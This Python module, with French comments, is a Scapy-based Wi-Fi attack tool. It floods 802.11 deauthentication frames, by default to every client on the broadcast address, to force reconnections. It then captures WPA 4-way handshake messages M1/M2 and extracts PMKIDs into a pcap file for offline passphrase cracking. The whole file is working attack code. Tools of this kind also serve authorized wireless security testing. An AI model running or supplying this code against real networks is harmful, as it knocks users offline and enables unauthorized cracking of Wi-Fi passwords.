"""Capture ciblée de handshake 4-way et de PMKID."""
import time

from scapy.all import (EAPOL, Dot11, Dot11Deauth, PcapWriter, RadioTap,
                       sendp, sniff)

KDE_OUI = b"\x00\x0f\xac"


def _key_info(raw: bytes) -> int:
    return int.from_bytes(raw[1:3], "big")


def _extract_pmkid(raw: bytes):
    """Cherche le PMKID dans les données de clé (KDE OUI 00:0f:ac type 4)."""
    try:
        kd = raw[98:]
        i = 0
        while i + 6 <= len(kd):
            if kd[i] == 0xdd:
                ln = kd[i + 1]
                body = kd[i + 2:i + 2 + ln]
                if body[:3] == KDE_OUI and len(body) >= 20 and body[3] == 0x04:
                    return body[4:20].hex()
                i += 2 + ln
            else:
                i += 1
    except Exception:
        pass
    return None


def deauth(iface: str, bssid: str, sta: str = "ff:ff:ff:ff:ff:ff", count: int = 8):
    pkt = (RadioTap() /
           Dot11(type=0, subtype=12, addr1=sta, addr2=bssid, addr3=bssid) /
           Dot11Deauth(reason=7))
    sendp(pkt, iface=iface, count=count, inter=0.15, verbose=False)


def capture_handshake(iface: str, bssid: str, out: str,
                      sta: str | None = None, timeout: int = 90,
                      force: bool = True) -> dict:
    """Capture M1/M2 (+PMKID) et écrit un pcap. Renvoie un état structuré."""
    state = {"m1": None, "m2": None, "pmkid": None, "frames": []}
    writer = PcapWriter(out, append=True, sync=True)
    start = time.time()
    last_deauth = 0.0

    def handler(pkt):
        nonlocal last_deauth
        if not pkt.haslayer(EAPOL):
            return
        d = pkt[Dot11]
        if d.addr3 != bssid.lower():
            return
        raw = bytes(pkt[EAPOL])
        if len(raw) < 99:
            return
        ki = _key_info(raw)
        writer.write(pkt)

        if ki & 0x0080 and not ki & 0x0040:          # M2 : MIC, pas d'ACK
            if state["m2"] is None:
                state["m2"] = d.addr1
        elif ki & 0x0040 and not ki & 0x0080:        # M1 : ACK, pas de MIC
            if state["m1"] is None:
                state["m1"] = d.addr1
            pid = _extract_pmkid(raw)
            if pid:
                state["pmkid"] = pid

        if force and time.time() - last_deauth > 20:
            deauth(iface, bssid, sta or "ff:ff:ff:ff:ff:ff")
            last_deauth = time.time()

    if force:
        deauth(iface, bssid, sta or "ff:ff:ff:ff:ff:ff")

    while time.time() - start < timeout:
        sniff(iface=iface, prn=handler, store=False, timeout=5)
        if state["m1"] and state["m2"] and state["pmkid"]:
            break
        if state["m1"] and state["m2"] and not force:
            break

    writer.close()
    state["valid_handshake"] = bool(state["m1"] and state["m2"])
    state["elapsed"] = round(time.time() - start, 1)
    state["pcap"] = out
    return state